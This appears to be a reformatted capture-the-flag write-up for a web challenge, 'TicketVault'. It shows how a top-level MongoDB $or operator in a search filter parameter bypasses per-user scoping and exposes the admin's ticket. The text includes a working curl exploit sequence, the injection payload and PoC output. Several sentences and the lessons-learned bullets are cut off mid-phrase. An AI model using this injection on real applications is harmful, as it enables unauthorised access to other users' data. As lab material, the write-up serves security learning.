# TicketVault — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C4B48CF905DF728F`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/web/ticketvault.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/web/ticketvault.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

TicketVault is a small internal "support portal" built with Express + MongoDB + express-session. Each user registers, logs in, creates tickets (subject/content) and can only view their own tickets. The hint says the admin has a ticket containing the flag, and points at the ticket-fetch route and access-control logic. Provided source: server.js + package.json (no db.js / utils/sanitize.js / utils/ticketFilter.js were included, so those had to be inferred/confirmed against the live server).

## Concept

By experimentation against the live /tickets/search endpoint (two test accounts, each with one distinctively-named ticket) I determined exactly how the scoping breaks: Supplying filter={"owner":""} did not work — the server still only returned the caller's own ticket. So a direct top-level owner key in the attacker's JSON gets overridden/ignored by the forced scope (e.g. { ...parsedFilter, owner: session.username }, or an explicit re-assignment after parsing). Supplying a filter containing a MongoDB operator key at the top level, specifically $or, bypassed the scoping entirely: GET /tickets/search?filter={"$or":[{"owner":""},{"owner":""}]} returned both users' tickets — i.e. as soon as $or i

## Objective

Reproduce the documented solution for TicketVault — Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- Recon (command 2)
- Vulnerability
- Exploit

## Tools

curl, python

## Phases

### recon: Recon

Reading server.js, the relevant routes are: /tickets hard-codes { owner: req.session.username } — that route is safe. /tickets/search, however, delegates the whole filter construction to buildScopedFilter(req) from utils/ticketFilter.js (not included in the handout, so its behavior had to be probed against the live app). The rendered /tickets page revealed an "Advanced filter (JSON, power users)" input bound to a filter query parameter: This is a classic shape for a NoSQL filter-injection / brok

```js
app.get('/tickets', requireAuth, async (req, res) => {
  const db = getDb();
  const tickets = await db.collection('tickets').find({ owner: req.session.username }).toArray();
  res.render('tickets', { tickets, username: req.session.username, q: '' });
});

app.get('/tickets/search', requireAuth, async (req, res) => {
  const db = getDb();
  const filter = buildScopedFilter(req);
  const tickets = await db.collection('tickets').find(filter).toArray();
  res.render('tickets', { tickets, username: req.session.username, q: req.query.q || '' });
});
```

### recon: Recon (command 2)

Reading server.js, the relevant routes are: /tickets hard-codes { owner: req.session.username } — that route is safe. /tickets/search, however, delegates the whole filter construction to buildScopedFilter(req) from utils/ticketFilter.js (not included in the handout, so its behavior had to be probed against the live app). The rendered /tickets page revealed an "Advanced filter (JSON, power users)" input bound to a filter query parameter: This is a classic shape for a NoSQL filter-injection / brok

Documented artifact:

  
  
    Advanced filter (JSON, power users)
    
  
  Search

### analysis: Vulnerability

By experimentation against the live /tickets/search endpoint (two test accounts, each with one distinctively-named ticket) I determined exactly how the scoping breaks: Supplying filter={"owner":""} did not work — the server still only returned the caller's own ticket. So a direct top-level owner key in the attacker's JSON gets overridden/ignored by the forced scope (e.g. { ...parsedFilter, owner: session.username }, or an explicit re-assignment after parsing). Supplying a filter containing a Mon

Documented artifact:
GET /tickets/search?filter={"$or":[{"owner":{"$exists":true}}]}

**Expected:** returned the caller's own ticket.

### exploitation: Exploit

1. Register a throwaway account (no privileges needed beyond authentication — requireAuth only checks req.session.username is set). 2. Request /tickets/search with a filter query parameter containing a top-level $or clause that matches all documents. 3. Parse the HTML response for the ticket whose owner is exactly admin. Full automated PoC: /home/le_geek/bugpwn/TicketVault/exploit.py Note: the dumped ticket list also contained several decoy/"canary" tickets planted by other competitors (owners l

```bash
# 1. Register
curl -s -c ck.txt -X POST http://{target_ip}:3001/register \
  -d "username=exploit_user&password=<REDACTED_SECRET>"

# 2. Dump every ticket via the $or-based scope bypass
curl -s -G -b ck.txt "http://{target_ip}:3001/tickets/search" \
  --data-urlencode 'filter={"$or":[{"owner":{"$exists":true}}]}' \
  -o alltickets.html

# 3. Extract admin's ticket
grep -i -B2 -A2 'owner: admin<' alltickets.html
```

### exploitation: Exploit (command 2)

1. Register a throwaway account (no privileges needed beyond authentication — requireAuth only checks req.session.username is set). 2. Request /tickets/search with a filter query parameter containing a top-level $or clause that matches all documents. 3. Parse the HTML response for the ticket whose owner is exactly admin. Full automated PoC: /home/le_geek/bugpwn/TicketVault/exploit.py Note: the dumped ticket list also contained several decoy/"canary" tickets planted by other competitors (owners l

```bash
python3 -I exploit.py http://{target_ip}:3001
[+] Registered/logged in as exploit_279744
[+] Requesting: http://{target_ip}:3001/tickets/search?filter=%7B%22%24or%22...
[!] Found admin's ticket:
    subject: Root cause analysis - incident 2024-03
    content: Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>

[FLAG] <REDACTED_FLAG>
```

### flag_recovery: Flag

(Confirmed in the ticket titled "Root cause analysis - incident 2024-03", owner: admin, content: "Postmortem notes for the March incident. Access recovery token: <REDACTED_SECRET>")

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- Never pass user-supplied filter objects to a database driver,
- If scoping must be merged with a user filter, make the ownership
- Add tests asserting that /tickets/search never returns documents

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/web/ticketvault.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/web/ticketvault.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
